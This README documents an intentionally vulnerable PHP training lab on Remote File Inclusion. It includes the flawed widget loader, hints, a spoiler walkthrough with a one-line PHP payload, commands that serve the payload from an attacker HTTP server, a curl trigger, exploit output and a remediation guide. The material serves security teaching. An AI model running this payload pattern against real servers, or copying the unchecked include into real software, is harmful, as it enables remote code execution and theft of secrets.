# PHP Lab 01 — Remote File Inclusion (RFI)

[![CI](https://github.com/issamdbg/php-lab-rfi/actions/workflows/ci.yml/badge.svg)](https://github.com/issamdbg/php-lab-rfi/actions/workflows/ci.yml)
![PHP](https://img.shields.io/badge/PHP-8.1%2B-777bb4?logo=php&logoColor=white)
![Docker](https://img.shields.io/badge/Docker-ready-2496ed?logo=docker&logoColor=white)
![License](https://img.shields.io/badge/license-MIT-green.svg)
![Intentionally vulnerable](https://img.shields.io/badge/status-intentionally%20vulnerable-critical)

> **Aegis Labs · Lab 01** — A deliberately vulnerable PHP application that teaches **Remote File Inclusion (RFI)** through a realistic internal team portal, with **dynamic per-instance flags**, a guided challenge UI, an automated exploit, and a complete remediation guide.

> [!WARNING]
> **Educational use only.** This repository contains intentionally insecure code. Run it on `127.0.0.1` only — never deploy it to a public server, shared hosting, or an untrusted network.

---

## Table of contents

- [Why this lab](#why-this-lab)
- [The target: Aurora Portal](#the-target-aurora-portal)
- [Vulnerability at a glance](#vulnerability-at-a-glance)
- [Architecture](#architecture)
- [Quick start](#quick-start)
- [The challenge](#the-challenge)
- [Solution (spoilers)](#solution-spoilers)
- [Dynamic flags](#dynamic-flags)
- [Remediation](#remediation)
- [Testing & CI](#testing--ci)
- [Project structure](#project-structure)
- [Aegis Labs series](#aegis-labs-series)
- [Disclaimer](#disclaimer)
- [License](#license)

---

## Why this lab

Remote File Inclusion is the bug class that defined PHP security in the mid-2000s: a template loader accepted a URL, PHP fetched the remote file, and the attacker's code ran on the server. `allow_url_include` has defaulted to `Off` since PHP 5.2 and has been deprecated since PHP 7.4 — yet legacy applications, forgotten `php.ini` overrides, and CTF-style deployments still switch it back on.

This lab strips the problem down to its essence: a widget loader that treats a URL as a template path. There is no filter to bypass and no encoding trick to learn — the lesson is understanding *why* `include('http://…')` is not "fetching data" but "running someone else's code inside your process".

| Skill | What you practise |
|---|---|
| Source review | Trace `$_GET['widget']` through the scheme check into `include()` |
| Stream wrappers | Use the HTTP wrapper and `allow_url_include` to deliver a PHP file from a server you control |
| Exploitation | Recover a secret stored **outside** the document root by executing code in the target process |
| Impact | Explain why RFI is direct remote code execution, not a file-read bug |
| Remediation | Replace remote includes with a local allow-list and turn `allow_url_include` off |

**Vulnerability class:** CWE-98 (PHP Remote File Inclusion) / CWE-829 (Inclusion of Functionality from Untrusted Control Sphere)  
**Difficulty:** Easy · **Time:** 10–20 minutes · **Flag format:** `FLAG{rfi_<32 hex>}`

---

## The target: Aurora Portal

**Aurora Portal** is a small internal team hub for a fictional "Platform Operations" group. Its headline feature is a **remote widget loader**: teams host status boards and announcements on their own servers, and Aurora pulls the template in with the `widget` query parameter:

```text
http://127.0.0.1:8081/?widget=http://127.0.0.1:9099/shell.txt
```

Leave the parameter empty and Aurora renders its built-in welcome widget from `public/widgets/welcome.php`. Supply an `http(s)://` URL and the loader fetches that remote template and renders its output in the "Rendered widget" card.

The operations team keeps the runtime secret — the lab flag — in `storage/flag.txt`, **outside** the public web root. Static requests for it are impossible. Your job is to make Aurora execute a template you control and read the flag from inside the application process.

---

## Vulnerability at a glance

`public/index.php`:

```php
$widget = trim((string) ($_GET['widget'] ?? ''));

if ($widget === '') {
    ob_start();
    include __DIR__ . '/widgets/welcome.php';   // local template
    $widgetOutput = (string) ob_get_clean();
} elseif (preg_match('#^https?://#i', $widget) === 1) {
    $widgetSource = $widget;

    ob_start();
    // VULNERABLE: user-controlled URL reaches include() with no allow-list.
    include $widget;
    $widgetOutput = (string) ob_get_clean();
} else {
    $widgetError = 'Widget source must be an http(s) URL, …';
}
```

Three problems compound here:

1. **A scheme check is not a trust boundary.** `preg_match('#^https?://#i', …)` accepts *any* HTTP(S) URL — an attacker's host, a loopback service, anything reachable from the server.
2. **`include` executes code.** With `allow_url_include=1` (enabled on purpose for this lab), PHP downloads the remote file and runs it in the current process. The MIME type and the `.txt` extension are irrelevant: PHP only looks for `<?php` tags.
3. **Included code inherits the application's context.** `src/bootstrap.php` runs before the widget is loaded, so the remote file can use constants such as `FLAG_PATH` and read `storage/flag.txt` with the web server's privileges.

---

## Architecture

```mermaid
flowchart LR
    U["Browser / curl"] -->|"GET /?widget=http://127.0.0.1:9099/shell.txt"| B["public/index.php"]
    B --> C{"widget matches<br/>^https?:// ?"}
    C -->|"yes"| D["include $widget<br/>(allow_url_include=1)"]
    D -->|"HTTP GET /shell.txt"| A["Attacker HTTP server<br/>solution/payload/shell.txt"]
    A -->|"PHP source code"| D
    D -->|"executes in-process, reads FLAG_PATH"| E[("storage/flag.txt<br/>outside web root")]
    E -->|"PWNED:FLAG{...}:END"| U
```

```text
public/                    ← web root (only this directory is served)
├── index.php              ← Aurora portal + remote widget loader (vulnerable include)
├── submit.php             ← dynamic flag verification
├── widgets/
│   └── welcome.php        ← built-in local widget template
└── assets/lab.css

src/
├── bootstrap.php          ← constants (incl. FLAG_PATH) + shared includes
├── Flag.php               ← dynamic flag generation / rotation / verification
└── layout.php             ← shared layout + mission panel

storage/                   ← runtime state, NOT web-accessible, git-ignored
└── flag.txt               ← generated per instance: FLAG{rfi_<32 hex>}

solution/
├── exploit.py             ← automated PoC: in-process attacker server + flag extraction
└── payload/shell.txt      ← one-line PHP payload served by the attacker server
```

---

## Quick start

### Option A — plain PHP (no Docker)

Requirements: **PHP 8.1+** with the built-in server (tested on PHP 8.5), plus **Python 3.9+** for the automated exploit. The run scripts pass `-d allow_url_include=1 -d allow_url_fopen=1` explicitly, so the lab works even if your system `php.ini` does not load the bundled one.

```bash
git clone https://github.com/issamdbg/php-lab-rfi.git
cd php-lab-rfi
./scripts/run.sh            # Linux / macOS
```

```powershell
git clone https://github.com/issamdbg/php-lab-rfi.git
cd php-lab-rfi
./scripts/run.ps1           # Windows PowerShell
```

Open <http://127.0.0.1:8081>. The first request generates `storage/flag.txt` automatically.

### Option B — Docker Compose

```bash
docker compose up --build
# → http://127.0.0.1:8081
```

The compose file publishes the port on `127.0.0.1` only and stores runtime state in a named volume (`lab-storage`). To deliver the payload you have two choices:

**1. Attacker server on the host (Docker Desktop)** — serve `solution/payload` on port `9099` and use `host.docker.internal` so the container can reach your machine:

```bash
python3 -m http.server 9099 --bind 127.0.0.1 --directory solution/payload
# then open:
http://127.0.0.1:8081/?widget=http://host.docker.internal:9099/shell.txt
```

**2. Bundled attacker container** — start the optional `attacker` service, which serves `solution/payload` read-only on the compose network:

```bash
docker compose --profile attacker up -d
# then open:
http://127.0.0.1:8081/?widget=http://attacker:9099/shell.txt
```

> When running the automated exploit from the host against the Docker target, tell it which hostname the *container* should use to call back: `python3 solution/exploit.py --callback-host host.docker.internal --submit`.

### Useful commands

| Task | Plain PHP | Docker |
|---|---|---|
| Start the lab | `./scripts/run.ps1` or `./scripts/run.sh` | `docker compose up --build` |
| Serve the payload manually | `python3 -m http.server 9099 --bind 127.0.0.1 --directory solution/payload` | `docker compose --profile attacker up -d` |
| Rotate the flag | `php scripts/reset.php` | `docker compose exec web php scripts/reset.php` |
| Run the exploit | `python3 solution/exploit.py --submit` | From the host (Docker Desktop): `python3 solution/exploit.py --callback-host host.docker.internal --submit` |
| Run the E2E test | `python3 tests/e2e.py` | `docker build -t php-lab-rfi .` |

> If port `8081` is busy, set `LAB_PORT=9000` before running `run.ps1` / `run.sh`.

---

## The challenge

**Objective:** recover the per-instance flag stored in `storage/flag.txt` and submit it on `/submit.php` (or the form in the mission panel).

The loader behaves like this:

```text
index.php                     →   public/widgets/welcome.php (local template)
index.php?widget=http://…     →   remote URL fetched and included by PHP
```

The developer added a check that the source starts with `http://` or `https://`. Your goal is to turn that "remote template" feature into code execution on the Aurora server.

### Hints

<details>
<summary>Hint 1 — Follow the input</summary>

The `widget` parameter is checked only with `preg_match('#^https?://#i', $widget)` and then passed straight to `include()`. Nothing verifies the host, the path, or the content that comes back.

</details>

<details>
<summary>Hint 2 — Bring your own template</summary>

You do not need a bug on the target to host a file — run any HTTP server you control. Python's built-in `http.server` is enough. Serve a file containing PHP code; because `allow_url_include` is enabled, the target downloads it, executes it in its own PHP process, and renders the output in the widget card.

</details>

<details>
<summary>Hint 3 — The payload</summary>

Use this one-line payload:

```php
<?php echo 'PWNED:' . @file_get_contents(FLAG_PATH) . ':END'; ?>
```

Save it as `solution/payload/shell.txt` (already provided), serve the folder on port `9099`:

```bash
python3 -m http.server 9099 --bind 127.0.0.1 --directory solution/payload
```

and request:

```text
http://127.0.0.1:8081/?widget=http://127.0.0.1:9099/shell.txt
```

`FLAG_PATH` is a PHP constant defined by the application bootstrap (`src/bootstrap.php`) before the widget is included, so your payload can use it directly. In a real black-box assessment you would not know that constant — you would read known paths, inspect environment variables and config files, or simply run commands to locate the flag.

</details>

---

## Solution (spoilers)

<details>
<summary>Click to reveal the step-by-step solution</summary>

### 1. Confirm normal behaviour

```bash
curl -s http://127.0.0.1:8081/ | grep -o 'Welcome to Aurora Portal'
```

### 2. Start an attacker HTTP server

The repository ships the payload at `solution/payload/shell.txt`:

```php
<?php echo 'PWNED:' . @file_get_contents(FLAG_PATH) . ':END'; ?>
```

Serve that folder on port `9099`:

```bash
python3 -m http.server 9099 --bind 127.0.0.1 --directory solution/payload
```

Using Docker? Either run this on the host and use `http://host.docker.internal:9099/shell.txt`, or run `docker compose --profile attacker up -d` and use `http://attacker:9099/shell.txt`.

### 3. Trigger the remote include

Open the URL in a browser:

```text
http://127.0.0.1:8081/?widget=http://127.0.0.1:9099/shell.txt
```

or use curl:

```bash
curl -s "http://127.0.0.1:8081/?widget=http://127.0.0.1:9099/shell.txt" \
  | grep -o 'FLAG{rfi_[0-9a-f]\{32\}}'
# FLAG{rfi_<32 hex characters>}
```

The "Rendered widget" card shows the payload output, `PWNED:FLAG{rfi_…}:END`. The widget URL is URL-encoded in the request line by clients that encode reserved characters (`http%3A%2F%2F…`); PHP decodes it before the loader runs.

### 4. Submit the flag

Open <http://127.0.0.1:8081/submit.php>, paste the flag, and verify — or let the automated exploit do everything (temporary attacker server + request + extraction + submission):

```bash
python3 solution/exploit.py --submit
```

```text
[*] Target  : http://127.0.0.1:8081
[*] Attacker: http://127.0.0.1:43127/shell.txt
[*] Request : /?widget=http://127.0.0.1:43127/shell.txt
[+] Flag recovered: FLAG{rfi_...}
[+] Submission : accepted
```

### 5. Prove the flag is dynamic

```bash
php scripts/reset.php
python3 solution/exploit.py --submit      # returns the new flag
```

The old flag is now rejected by `/submit.php`.

A full walkthrough — including `allow_url_include` history, Docker variants, escalation to a full webshell, and detection ideas — is in [`docs/WRITEUP.md`](docs/WRITEUP.md).

</details>

---

## Dynamic flags

The flag is **never committed and never hardcoded**:

- `Flag::rotate()` creates `FLAG{rfi_<32 hex>}` from `random_bytes(16)`.
- It is stored in `storage/flag.txt` outside the document root (mode `0640`), ignored by `.gitignore` and `.dockerignore`.
- Verification uses `hash_equals()` (constant-time comparison), so the submit endpoint cannot be used as a timing oracle.
- Each fresh clone, container, or `php scripts/reset.php` call produces a **new** flag. Sharing a flag from a writeup is useless.
- The E2E test rotates the flag mid-run and asserts that the exploit recovers the new value and that the previous value is rejected.

---

## Remediation

The fix is not "block URLs in the `widget` parameter" — it is to stop treating a request parameter as a file path at all:

```php
$widgets = [
    'welcome' => __DIR__ . '/widgets/welcome.php',
];

$slug = (string) ($_GET['widget'] ?? 'welcome');
$template = $widgets[$slug] ?? null;

if ($template === null) {
    http_response_code(400);
    $widgetError = 'Unknown widget. Available widgets: welcome.';
} else {
    ob_start();
    include $template;      // path comes from a server-side allow-list
    $widgetOutput = (string) ob_get_clean();
}
```

**Defence in depth**

- Never pass a URL (or any request-controlled string) to `include`, `require`, `include_once`, or `require_once`.
- If remote widgets are a genuine requirement, fetch them as **data** with an HTTP client (allow-listed hosts, timeouts, size limits), validate the payload, and render escaped values — never execute remote content.
- Keep `allow_url_include=Off` (the PHP default) and `allow_url_fopen=Off` unless a specific, validated feature needs outbound HTTP; use the curl extension with an allow-list instead.
- Restrict the process with `open_basedir`, a non-root user, read-only filesystem mounts, and egress filtering.
- Log and alert on `http(s)://` values in template/include parameters and on outbound HTTP requests from PHP workers.

See [`docs/REMEDIATION.md`](docs/REMEDIATION.md) for the full vulnerable-vs-fixed diff, a safe "remote widget as data" pattern, and the regression test checklist.

---

## Testing & CI

The repository ships with a zero-dependency end-to-end test that starts the PHP built-in server (with `allow_url_include=1` and `allow_url_fopen=1`) on a free local port and verifies:

1. the portal renders normally with the local welcome widget, and non-http(s) widget sources are rejected;
2. `solution/exploit.py --submit` starts its own attacker server, recovers the current flag, and `/submit.php` accepts it;
3. rotating the flag changes the value, the stale flag is rejected, and the exploit recovers the rotated flag.

```bash
python3 tests/e2e.py
# PASS  php-lab-rfi end-to-end  (flag1=FLAG{rfi_1a2b3c4d5...  flag2=FLAG{rfi_9f8e7d6c5...)
```

GitHub Actions runs on every push and pull request:

- **PHP 8.3 & 8.4** — `php -l` across all sources + `tests/e2e.py`
- **Docker** — image build check

Run the same checks locally:

```bash
find . -name '*.php' -not -path './storage/*' -print0 | xargs -0 -n1 php -l
python3 tests/e2e.py
docker build -t php-lab-rfi .
```

> On PHP 8.5+ the CLI prints a startup deprecation notice for `allow_url_include` when the server starts. It goes to the server log only (`display_errors=0`, `log_errors=1`) and never appears in HTTP responses.

---

## Project structure

```text
php-lab-rfi/
├── README.md                     ← this file
├── LICENSE                       ← MIT
├── Dockerfile / compose.yaml     ← container setup (127.0.0.1 only, optional attacker service)
├── php.ini                       ← lab runtime settings (intentionally enables allow_url_include)
├── public/                       ← web root
│   ├── index.php                 ← Aurora portal + vulnerable widget loader
│   ├── submit.php                ← flag verification
│   ├── widgets/welcome.php       ← built-in local widget template
│   └── assets/lab.css            ← UI stylesheet (no external deps)
├── src/
│   ├── bootstrap.php             ← constants (FLAG_PATH) and includes
│   ├── Flag.php                  ← dynamic flag lifecycle
│   └── layout.php                ← shared layout and mission panel
├── storage/                      ← runtime state (git-ignored)
│   └── flag.txt                  ← generated per instance: FLAG{rfi_<32 hex>}
├── scripts/
│   ├── reset.php                 ← rotate the flag
│   ├── run.ps1 / run.sh          ← plain-PHP launchers (pass the RFI flags with -d)
├── solution/
│   ├── exploit.py                ← automated PoC (stdlib only)
│   └── payload/shell.txt         ← one-line PHP payload for manual attacks
├── tests/e2e.py                  ← end-to-end test (stdlib only)
├── docs/
│   ├── WRITEUP.md                ← full offensive walkthrough
│   └── REMEDIATION.md            ← vulnerable vs fixed code
└── .github/workflows/ci.yml      ← lint, E2E, Docker build
```

---

## Aegis Labs series

| # | Lab | Repo | Focus |
|---|---|---|---|
| **01** | **Remote File Inclusion** | **`php-lab-rfi`** (this repo) | `allow_url_include`, attacker-hosted PHP |
| 02 | Local File Inclusion | [`php-lab-lfi`](https://github.com/issamdbg/php-lab-lfi) | Traversal, filter bypass, include to disclosure |
| 03 | SQL Injection | [`php-lab-sql-injection`](https://github.com/issamdbg/php-lab-sql-injection) | Auth bypass, UNION extraction |
| 04 | Session Hijacking | [`php-lab-session-hijack`](https://github.com/issamdbg/php-lab-session-hijack) | Predictable session IDs, cookie weaknesses |
| 05 | JWT (`alg:none`) | [`php-lab-jwt`](https://github.com/issamdbg/php-lab-jwt) | Hand-rolled JWT, signature bypass |

---

## Disclaimer

This project is provided **for education and authorised security testing only**. It is intentionally vulnerable. The author is not responsible for misuse, damage, or legal consequences resulting from running or adapting this code outside a controlled, local environment. Only test systems you own or have explicit written permission to test.

---

## License

[MIT](LICENSE) © 2026 ISSAM (issamdbg)
